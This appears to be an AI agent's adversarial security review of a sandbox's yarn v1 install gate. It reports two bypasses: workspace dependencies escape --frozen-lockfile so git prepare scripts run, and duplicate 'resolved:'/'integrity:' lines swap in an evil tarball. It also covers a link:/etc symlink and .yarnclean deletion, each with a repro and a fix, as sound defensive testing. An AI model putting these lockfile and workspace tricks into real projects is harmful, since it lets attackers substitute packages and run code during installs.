> Written by a Claude agent (claude-opus-5-5) directed by the author, 2026-12-14: first adversarial check of the yarn v1 support (B1, B2), at commit `eb74ed4`.
> Kept as written, except that scratch-folder and home-directory paths are replaced by `<scratch>` or removed.
> The scripts and scratch folders it names were not kept. Commit ids are from before the history rewrite
> ([COMMIT-MAP.md](../COMMIT-MAP.md)).

# Adversarial check: yarn v1 branch (worktree-agent-aa7e93ea0660a0584, f000e4b..eb74ed4)

Verdict: **2 BROKEN, 3 PARTIAL, the rest OK.** Both BROKEN items are gate bypasses that a single PR can use, with no finding raised.

All install tests ran in throwaway `--network none` containers built from the pinned `node:18-bullseye@sha256:0d9e9a8d…` image (yarn 1.22.22). The containers matched the sandbox's run: uid 10001, read-only root, cap-drop ALL, tmpfs `/sandbox`, the exact `YARN_CMD` string from `installers.py`, and `YARN_ENV` plus the fixed env. A local node HTTP server on 127.0.0.1 played the tarball host. Nothing ran npm or yarn on the host.

## 1. Install-time code execution and config bypass

| Check | Result |
|---|---|
| `--no-default-rc` vs repo `.yarnrc` (`yarn-path`, `registry`, `ignore-scripts false`), parent `/sandbox/.yarnrc` (`yarn-path`), repo `.npmrc` (`registry`), `.yarnrc.yml` | **OK.** No canary was written, and only the lockfile URL was fetched. A control run without `--no-default-rc` did run the `yarn-path` hijack, so the test is valid. `YARN_*`/`npm_config_*` env comes only from our code. |
| `--ignore-scripts`: root pre/post/prepare scripts, a dep's pre/install/postinstall, an implicit `binding.gyp` | **OK.** No canaries. |
| `link:` / `file:` / tarball-URL deps in the **root** package.json with no lock entry | **OK.** `--frozen-lockfile` fails ("lockfile needs to be updated"). A `file:` entry that is in the lock has no `resolved`, so the gate flags it. |
| A registry dep in the root package.json with no lock entry | **OK.** frozen fails. It does query registry metadata first, which goes through the allowed host. |
| git dep `prepare` vs `--ignore-scripts` | **BROKEN (see B2).** yarn's git fetcher runs the dep's `install` and `prepare` scripts even with `--ignore-scripts`. Repro: `git_prepare`, a lock entry `resolved "git+file:///tmp/bar.git#<sha>"`. At the root level the gate does flag that entry as `non_registry_resolved`, and the proxy blocks GitHub. In a workspace, though, no lock entry is needed (B2). |
| `resolutions` / `workspaces` fields | **OK.** `scripts_check._TEST_CONFIG` flags any change to them. |
| `.yarn-offline-mirror` | **OK.** It can only be set from an rc file, and those are ignored. |
| `link:` symlinks escaping the volume | **PARTIAL.** In a workspace (B2), yarn creates `node_modules/etcpkg -> ../../../etc`. The host export's tar `data` filter refuses it (`LinkOutsideDestinationError`), so the install fails closed. There is no host escape, but it is a denial of service. |
| `.yarnclean` | **PARTIAL (low).** It is neither skipped nor flagged. A PR that adds `.yarnclean` containing `index.js` made yarn delete `node_modules/foo/index.js` at install time (repro `yarnclean`). It can only delete files, not add code. Fix: add it to `INSTALL_SKIP` (checks.py:36) and to `npmrc_check.WATCHED` (npmrc_check.py:18). `installConfig` (PnP) is not watched either: low risk. |

### B2 (BROKEN): in a yarn workspace, `--frozen-lockfile` does not pin workspace deps. Install-time code runs and unpinned packages come in, with zero findings

yarn 1.22 does **not** fail `--frozen-lockfile` when a *workspace* package.json declares a dep that is missing from yarn.lock. Verified in the containers:

- `frozen_ws`: `packages/a` adds `"bar": "^1.0.0"`. yarn resolved it live from the registry, fetched it, installed it and exited 0. The same dep in the root package.json fails (`frozen_root`).
- `ws_git`: `packages/a` adds `"bar": "git+file:///sandbox/repo/vendor/bar.git"`, a bare repo committed in the PR, so no network is needed. The exit code was 0 and `$ touch /tmp/CANARY_ws_git_prepare` **ran**: the dep's `prepare` script executes inside the install container despite `--ignore-scripts`.
- `ws_link`: `"etcpkg": "link:/etc"` exits 0 and creates the escaping symlinks above.

Gate verdict for the `frozen_ws` PR: `lockfiles.preflight` returns `Preflight(kind='yarn', findings=[], bumps=[])`, and `scripts_check.check`, `check_workspaces` and `npmrc_check.check` all return `[]`. Nothing checks workspace `dependencies` against yarn.lock. yarn.lock itself is unchanged, so `yarn_lock.check` sees nothing. The only precondition is that the base already has `workspaces`, which monorepos such as decap and simorgh do.

Bug locations:
- src/ddra/sandbox/installers.py:33-35: relies on `--frozen-lockfile` to pin the install.
- src/ddra/security/lockfiles.py:706-723: no check that every declared dependency in every workspace manifest has a matching yarn.lock entry.
- src/ddra/sandbox/installers.py:4 and docs/THREAT_MODEL.md:46: "no install script runs" / "installs never run scripts either way" are false for git deps.

Fix: in the preflight, for yarn, require that every `name@range` declared in the root and workspace manifests is a specifier in head yarn.lock (or a workspace package). Flag any `link:`, `file:`, `git`, `github:`, `portal:` or URL range in any manifest. Optionally run `yarn check --integrity` / `--verify-tree`, or compare yarn.lock before and after the install in the container.

## 2. yarn.lock parser robustness

### B1 (BROKEN): parser differential, where a `key: value` field overrides `resolved` and `integrity` and our parser never sees it

yarn's lockfile parser accepts `key: value` on a field line, and when a key repeats, the later value wins. Ours (`_FIELD`, src/ddra/security/yarn_lock.py:30) reads `resolved:` as a separate key named `"resolved:"`, stores it (yarn_lock.py:107,110) and then reads only `fields.get("resolved")` (yarn_lock.py:83).

Repro, run in the container with the real install command:
```
foo@^1.0.0:
  version "1.0.0"
  resolved "http://127.0.0.1:8080/good.tgz"
  integrity <sha512 of good>
  resolved: "http://127.0.0.1:8080/evil.tgz"
  integrity: <sha512 of evil>
```
yarn fetched **only `/evil.tgz`** and exited 0, and `require('foo')` returned `"EVIL"`.

Gate side: the base holds a genuine `left-pad@^1.3.0` registry entry. The head is the same entry plus `resolved: "https://registry.yarnpkg.com/evil-pkg/-/evil-pkg-6.6.6.tgz"` and `integrity: sha512-…`. Results:
- `yarn_lock.check(base, head) == []`
- `lockfiles.preflight(...) == Preflight(kind='yarn', findings=[], bumps=[])`

The entry is not even re-checked, because its parsed identity equals the base entry's. So any package published on npm can be installed under a trusted name. The egress proxy allows it, since the host is the registry. The PR would then be validated, and could be proposed, with yarn.lock pointing at that tarball.

Fix: refuse any indent-2 key that is not a plain identifier, or that ends in `:`, and any field line in `key: value` form. Better: treat any key other than `version`/`resolved`/`integrity`/`uid`/`dependencies`/`optionalDependencies` as malformed. Add a test.

### Other cases (all run through `yarn_lock.check`)

| Case | Result |
|---|---|
| quoted keys, multiple ranges, scoped names, CRLF, `registry.npmjs.org`, unquoted values | pass, correctly |
| uppercase host, trailing-dot host, `registry.yarnpkg.com.evil.com`, userinfo, port, http, another package's tarball, `%2e%2e`, `..` hidden in the version, query string, a non-sha fragment, an `npm:` alias, two names in one entry, missing integrity, a changed entry with a foreign URL | flagged |
| duplicate key line, duplicate field, quoted field key, U+2028 inside a quoted string, BOM, conflict markers, tab indent | `lockfile_malformed` (fails closed) |
| integrity that is sha1-only, multi-hash or garbage | **PARTIAL (low).** The gate accepts any non-empty string. yarn itself refuses garbage and multi-hash in these tests and accepts sha1-only. The URL is pinned to the registry anyway. |
| the same specifier in two different key lines | both entries are checked and yarn uses the later one. Each must pass the registry-form check, so at most this swaps in another registry version of the same package. Acceptable. |
| a 15.7 MB lockfile with 60k entries | 0.5 s when all entries are new, 0.8 s when identical: OK |

## 3. node_modules change (1ea294c)

- **Agent files:** OK. The deps volume is filled with `with_edits=False`. `CanonicalTree.from_dir` skips `node_modules` at every depth (canonical_tree.py:18). `path_policy` refuses writes into any `node_modules` (path_policy.py:31).
- **Symlinks:** OK. `find` without `-L` does not follow links, and `-type d` does not match a symlink. `cp -a` keeps links inside the check container. The host export uses the tar `data` filter, which I confirmed refuses an escaping link.
- **Size:** big monorepos can exceed the tmpfs and get `SETUP_FAILED`, which fails closed. decap 5178 still validated.
- **npm:** re-validated `hexojs__hexo-uglify__147` (trigger), `chris48s__v8r__22` (silent_break) and `sequelize__umzug__428` (trigger). All OK, and each kind matches the manifest.
- **Mutation:** reverting the copy to root-only fails `tests/sandbox/test_workspace_modules.py`, so the test catches it.

## 4. Case truth

- **Yarn re-validation:** `skovhus__jest-codemods__266` (trigger), `KnpLabs__server-side-renderer__209` (silent_break, node14) and `decaporg__decap-cms__5178` (trigger, install 107 s). All OK and all match the manifest. Result: 6/6 valid. The report is saved as `reviews/validate-report.json`.
- **Rejections, confirmed read-only:**
  - `huridocs__uwazi__5122`: manifest.patch context lines 32-34 hold `resolved "https://github.com/bcherny/json-schema-ref-parser.git#984282d…"`.
  - `prettier__prettier__10546`: the upstream yarn.lock at line 5432 holds `resolved "https://codeload.github.com/ikatyang/parse-srcset/tar.gz/54eb9c1…"`.
  - `paularmstrong__onerepo__595` and `docker__login-action__754`: both have `__metadata:` hunks and their Dockerfiles run `corepack enable && yarn install --immutable`, so they are Berry.
- **Unchanged files:** run1, every `*.expected.json` and every existing manifest case and rejection are byte-identical to f000e4b. The diff only adds 11 cases, 20 rejections and run2.
- **Minor provenance note:** run2 records carry `code_version: git:1ea294c-dirty`, not eb74ed4.

## 5. Licence: PARTIAL

Every file stored in full under `results/real-reference-run2/` is listed in its NOTICE.md, and each licence matches the manifest:

| Licence | Case | Files |
|---|---|---|
| **AGPL-3.0 (copyleft)** | 29ki__29k__3418 | `src/models/openAi.ts` |
| Apache-2.0 | matrix-org__matrix-js-sdk__4052 | `src/oidc/authorize.ts`, `src/oidc/validate.ts` (the Apache header is present in both) |
| MIT | algolia (2), decap 5178 (1), js-wacz (1), hexo-uglify (1), stylelint_d 185 and 709 (1 each), eslint-config-love (1), resium 609 (14), resium 625 (7), umzug (1), jest-codemods (1), tslint-to-eslint-config (5) | |

The remaining 6 records hold no files.

Problems:
- The AGPL file has no copyright or licence header, and the AGPL text is not shipped. AGPL §4 requires giving recipients a copy of the licence.
- The MIT files ship without their copyright and permission notices. NOTICE.md only points to the upstream LICENSE files.

Recommendation: drop `patch_b64` for 29k 3418 (keep hashes only), or vendor the licence texts and copyright lines next to the records.

## 6. Mutation spot-checks: OK (10 of 10 killed)

1. The proxy drops `registry.yarnpkg.com`.
2. `--no-default-rc` is removed.
3. The `resolved` regex accepts any host.
4. The `npm:` alias check is removed.
5. The both-lockfiles rule is removed.
6. The installer-change rule is removed.
7. `.yarnrc` is no longer watched by `npmrc_check`.
8. `.yarnrc` is no longer skipped from the install volume.
9. A symlinked lockfile is allowed.
10. The node_modules copy goes back to root-only (Docker test).

There is no test for B1 or B2, and both bypasses pass the current suite.

## 7. Full check: OK

| Check | Result |
|---|---|
| ruff check and format | clean |
| mypy | clean (336 files) |
| unit + integration + app | 1145 passed, 2 skipped (langgraph is not installed; dataset test). With `DDRA_DEPBENCH_DIR` set, `test_real_cases_build.py` gives 11 passed. |
| `tests/sandbox` + `tests/e2e/test_pr_flow.py` (`DDRA_REQUIRE_DOCKER=1`, DB `ddra_vyarn`) | 194 passed |
| score checks (all 7 runs, including real-reference-run2 at 14/14 repairs and 0/2 false accepts, plus `results/runs`) | rc 0 |
| `ddra-bench injection --static` | rc 0 |

## Cleanup

Both scratch worktrees are removed and pruned, and DB `ddra_vyarn` is dropped. The throwaway containers ran with `--rm` and none are left. No images were created; I used only the pinned images that were already local. Scratch fixtures are deleted. No GitHub writes and no paid calls.
